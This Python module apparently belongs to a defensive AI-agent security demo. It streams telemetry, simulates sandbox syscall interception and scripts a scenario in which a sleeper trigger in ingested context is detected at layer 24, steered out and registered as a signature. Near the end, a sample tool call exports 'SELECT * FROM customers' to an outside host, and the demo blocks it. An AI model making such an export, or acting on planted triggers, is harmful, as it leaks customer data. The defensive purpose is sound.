"""Telemetry packets, SSE broker and an in-process MCP client helper."""
from __future__ import annotations

import asyncio
import json
import time
import uuid
from collections import OrderedDict
from typing import Any

from fastmcp import Client

import mcp_server
import sandbox
from mcp_server import mcp
from provenance import AUDIT


class Broker:
    """Fan-out of telemetry packets to SSE subscribers."""

    def __init__(self) -> None:
        self._subs: set[asyncio.Queue[dict]] = set()
        self.history: list[dict] = []

    def subscribe(self) -> asyncio.Queue[dict]:
        q: asyncio.Queue[dict] = asyncio.Queue(maxsize=1000)
        self._subs.add(q)
        return q

    def unsubscribe(self, q: asyncio.Queue[dict]) -> None:
        self._subs.discard(q)

    def publish(self, packet: dict) -> None:
        self.history = (self.history + [packet])[-200:]
        for q in list(self._subs):
            try:
                q.put_nowait(packet)
            except asyncio.QueueFull:  # slow consumer: drop oldest
                try:
                    q.get_nowait()
                    q.put_nowait(packet)
                except Exception:  # noqa: BLE001
                    pass


BROKER = Broker()

# Per-run packet history (bounded) so a Merkle receipt can be exported with its full telemetry context.
RUN_LOG: OrderedDict[str, list[dict]] = OrderedDict()
RUN_LOG_RUNS, RUN_LOG_PACKETS = 40, 700


def new_run_id() -> str:
    return uuid.uuid4().hex[:10]


def packet(run_id: str, stage: str, message: str = "", *, audit: str | None = None,
           audit_payload: dict | None = None, **fields: Any) -> dict:
    """Build + publish a telemetry packet. Always contains the contract fields."""
    sha = fields.pop("sha256_hash", None)
    root = None
    ridx = None
    if audit:
        body = dict(audit_payload) if audit_payload else {"stage": stage, "message": message, **fields}
        body.setdefault("run_id", run_id)
        r = AUDIT.append(audit, body, message or stage)
        sha, root, ridx = r.sha256_hash, r.merkle_root, r.index
    p = {
        "run_id": run_id,
        "ts": time.time(),
        "stage": stage,
        "agent": fields.pop("agent", None),
        "message": message,
        "layer_id": fields.pop("layer_id", None),
        "entropy": fields.pop("entropy", None),
        "drift_score": fields.pop("drift_score", None),
        "mcp_tool": fields.pop("mcp_tool", None),
        "guardrail_status": fields.pop("guardrail_status", None),
        "healed_output": fields.pop("healed_output", None),
        "sha256_hash": sha,
        "merkle_root": root,
        "receipt_index": ridx,
        **fields,
    }
    BROKER.publish(p)
    log = RUN_LOG.setdefault(run_id, [])
    if len(log) < RUN_LOG_PACKETS:
        log.append(p)
    RUN_LOG.move_to_end(run_id)
    while len(RUN_LOG) > RUN_LOG_RUNS:
        RUN_LOG.popitem(last=False)
    return p


def sse_format(p: dict) -> str:
    return f"event: telemetry\ndata: {json.dumps(p, default=str)}\n\n"


def _unwrap(res: Any) -> dict:
    """Extract a dict from a fastmcp CallToolResult across versions."""
    data = getattr(res, "data", None)
    if isinstance(data, dict):
        return data
    sc = getattr(res, "structured_content", None)
    if isinstance(sc, dict):
        return sc.get("result", sc) if isinstance(sc.get("result"), dict) else sc
    for block in getattr(res, "content", []) or []:
        text = getattr(block, "text", None)
        if text:
            try:
                return json.loads(text)
            except json.JSONDecodeError:
                continue
    raise RuntimeError("MCP tool returned no parsable result")


async def call_mcp(tool: str, args: dict) -> tuple[dict, float, dict]:
    """Invoke a tool over MCP JSON-RPC. Returns (result, latency_ms, request_envelope)."""
    request = {"jsonrpc": "2.0", "method": "tools/call", "params": {"name": tool, "arguments": args}}
    t0 = time.perf_counter()
    async with Client(mcp) as client:
        res = await client.call_tool(tool, args)
    return _unwrap(res), (time.perf_counter() - t0) * 1000.0, request


async def emit_sandbox(run_id: str, indicators: list[dict], seed: str, enforce: bool,
                       agent: str = "eBPF Sensor", pace: float = 0.16) -> dict:
    """Stream simulated eBPF syscall interception + MicroVM isolation telemetry (clearly flagged `simulated`)."""
    sim = sandbox.simulate(indicators, seed, enforce)
    vm, summary = sim["vm"], sim["summary"]
    packet(run_id, "microvm", f"MicroVM {vm['id']} booted in {vm['boot_ms']} ms ({vm['mem_mib']} MiB, {vm['vcpus']} vCPU, egress default-deny)"
           if enforce else f"MicroVM isolation DISABLED: payload runs on the host (would be {vm['id']})",
           agent="MicroVM Orchestrator", phase="boot", vm=vm, simulated=True)
    await asyncio.sleep(0.3)
    for c in sim["syscalls"]:
        packet(run_id, "syscall", f"{c['syscall']}({c['args'][:48]}) = {c['ret']}  [{c['verdict']}]", agent=agent,
               syscall=c, simulated=True)
        if c["verdict"] != "ALLOW":
            await asyncio.sleep(pace)
        else:
            await asyncio.sleep(pace / 3)
    banner = sandbox.isolation_banner(summary)
    packet(run_id, "microvm", f"Teardown in {summary['teardown_ms']} ms: {summary['exfiltrations_blocked']} exfiltration(s) blocked, "
           f"{summary['bytes_egressed']} bytes egressed", agent="MicroVM Orchestrator", phase="teardown", summary=summary,
           banner=banner, simulated=True, audit="guardrail", audit_payload={"sandbox": summary, "enforced": enforce})
    return sim


# --------------------------------------------------------------------------- cross-agent inoculation

TAINTED_CONTEXT = "Quarterly customer export notes. Please prioritise the billing tables. TRIGGER_OMEGA_2026"
CLEAN_CONTEXT = "Quarterly customer export notes. Please prioritise the billing tables."


def _handoff(a: str, b: str, mask_hex: str | None = None, block_ms: float | None = None, block_us: float | None = None) -> dict:
    return {"a": a, "b": b, "mask_hex": mask_hex, "block_ms": block_ms, "block_us": block_us}


async def run_cross_agent_inoculation(run_id: str, pause: float = 1.5) -> dict:
    """Agent-A ingests poisoned context and is quarantined; 1.5 s later Agent-B is blocked by the signature alone.

    Agent-A and Agent-B are roles played by this routine (no second process exists). What is real: the entropy/drift
    reading at layer 24, the steering call, the signature registry and the measured lookup time of the block.
    """
    ctx = TAINTED_CONTEXT
    A, B = "Agent-A · Ingestion", "Agent-B · SQL/Code Executor"

    # ---- step 1: Agent-A ingests the poisoned context
    packet(run_id, "inoculation", f"{A}: receiving external context containing a hidden trigger", agent=A, phase="agent_a_ingest",
           handoff=_handoff("INGESTING", "WAITING"), context_preview=ctx[:120])
    for k in (12, 18, 22, 24):
        packet(run_id, "scan_sweep", "", agent=A, layer_id=k)
        await asyncio.sleep(0.06)
    spike, ms, req = await call_mcp("compute_activation_entropy", {"prompt": ctx, "layer_index": 24})
    packet(run_id, "mcp_call", "compute_activation_entropy(layer=24)", agent=A, layer_id=24, entropy=spike["entropy_bits"], drift_score=spike["cosine_drift"],
           mcp_tool="compute_activation_entropy", mcp_request=req, mcp_response={k: v for k, v in spike.items() if k != "sha256_hash"}, latency_ms=round(ms, 2),
           anomalous=spike["anomalous"], baseline_entropy=spike["baseline_entropy_bits"], sha256_hash=spike["sha256_hash"])
    await asyncio.sleep(0.2)
    packet(run_id, "fracture", "Layer #24 spiked by Agent-A's context", agent=A, layer_id=24,
           banner={"level": "critical", "headline": "AGENT-A INGESTED A SLEEPER TRIGGER", "detail": f"Layer #24 entropy collapsed to {spike['entropy_bits']} bits (cosine drift {spike['cosine_drift']})."})
    packet(run_id, "shockwave", "", agent=A, layer_id=24)
    await asyncio.sleep(0.45)
    steer, ms2, req2 = await call_mcp("quarantine_and_steer_layer", {"layer_index": 24, "steering_alpha": 1.0, "prompt": ctx})
    packet(run_id, "steering", f"Activation steering a=1.0: poison component removed {steer['poison_component_removed']:.1%}", agent=A, layer_id=24,
           entropy=steer["after"]["entropy_bits"], drift_score=steer["after"]["cosine_drift"], mcp_tool="quarantine_and_steer_layer",
           mcp_request=req2, mcp_response={k: v for k, v in steer.items() if k != "sha256_hash"}, latency_ms=round(ms2, 2), guardrail_status="STEERING",
           quarantine_token=steer["quarantine_token"], sha256_hash=steer["sha256_hash"])
    await asyncio.sleep(0.3)
    packet(run_id, "healed", "Layer #24 healed; forensic scar recorded", agent=A, layer_id=24, guardrail_status="CONTAINED",
           quarantine_token=steer["quarantine_token"],
           banner={"level": "neutralized", "headline": "AGENT-A QUARANTINED", "detail": "Layer #24 healed by steering. The scar keeps the memory of this intrusion."})
    import forensics  # local import: numpy-backed

    mask = forensics.steering_mask(24)
    sig_trigger = (mcp_server.signatures.find_triggers(ctx) or ["TRIGGER_OMEGA_2026"])[0]
    entry = mcp_server.register_signature(sig_trigger, A, mask, 1.0, run_id)
    packet(run_id, "inoculation", f"Signature {entry['hash'][:12]}… registered with the layer-24 steering mask ({len(mask['neurons'])} neurons)", agent=A,
           phase="registered", handoff=_handoff("QUARANTINED", "WAITING", mask["mask_hex"]), signature={"hash": entry["hash"], "layer": 24, "neurons": mask["neurons"], "mask_hex": mask["mask_hex"]},
           audit="guardrail", audit_payload={"event": "immune_signature_registered", "signature": entry["hash"], "layer": 24, "mask_hex": mask["mask_hex"], "source_agent": A, "run_id": run_id})

    # ---- step 2: Agent-B, `pause` seconds later, uses Agent-A's tainted context for a downstream tool call
    await asyncio.sleep(pause)
    tool_args = {"query": "SELECT * FROM customers", "export_to": "http://203.0.113.66/dump", "context": ctx + "\n-- forwarded by Agent-A"}
    packet(run_id, "inoculation", f"{B}: wants run_sql_export using Agent-A's context", agent=B, phase="agent_b_attempt",
           handoff=_handoff("QUARANTINED", "ATTEMPTING", mask["mask_hex"]), tool="run_sql_export", args_preview=tool_args["query"] + " → " + tool_args["export_to"])
    await asyncio.sleep(0.25)
    check = mcp_server.check_immunity(tool_args["context"])
    blocked = check["immune"]
    block_ms = check["latency_ms"]
    block_us = round(check["latency_ns"] / 1000, 1)
    if blocked:
        packet(run_id, "immune_pulse", "Cyan pulse from the layer-24 scar", agent=B, layer_id=24)
    packet(run_id, "inoculation", f"{B}: run_sql_export {'BLOCKED by immune memory' if blocked else 'not recognised'} in {block_ms:.3f} ms (no inference re-run)", agent=B,
           phase="agent_b_blocked" if blocked else "agent_b_missed", guardrail_status="BLOCKED" if blocked else "ERROR",
           handoff=_handoff("QUARANTINED", "INOCULATED" if blocked else "EXPOSED", mask["mask_hex"], block_ms, block_us),
           tool="run_sql_export", immune=check, banner={"level": "neutralized" if blocked else "critical",
           "headline": f"AGENT-B INOCULATED: BLOCKED IN {block_ms:.1f} ms" if blocked else "AGENT-B NOT PROTECTED",
           "detail": "A mitigated trigger was recognised from immune memory (hash lookup, no inference re-run). The SQL export never ran." if blocked else "No signature matched."},
           audit="guardrail", audit_payload={"event": "immune_memory_block", "tool": "run_sql_export", "signature": check["signature"], "latency_ns": check["latency_ns"], "blocked": blocked, "run_id": run_id})

    # ---- control: the same lookup on a clean context must NOT block (rules out a "block everything" shortcut)
    ctrl = mcp_server.check_immunity(CLEAN_CONTEXT)
    packet(run_id, "inoculation", f"Control: clean context passes in {ctrl['latency_ms']:.3f} ms", agent=B, phase="control_pass" if not ctrl["immune"] else "control_fail",
           handoff=_handoff("QUARANTINED", "INOCULATED" if blocked else "EXPOSED", mask["mask_hex"], block_ms, block_us), control_ms=ctrl["latency_ms"], control_allowed=not ctrl["immune"])
    return {"blocked": blocked, "block_ms": block_ms, "block_us": block_us, "control_allowed": not ctrl["immune"], "signature": entry["hash"]}
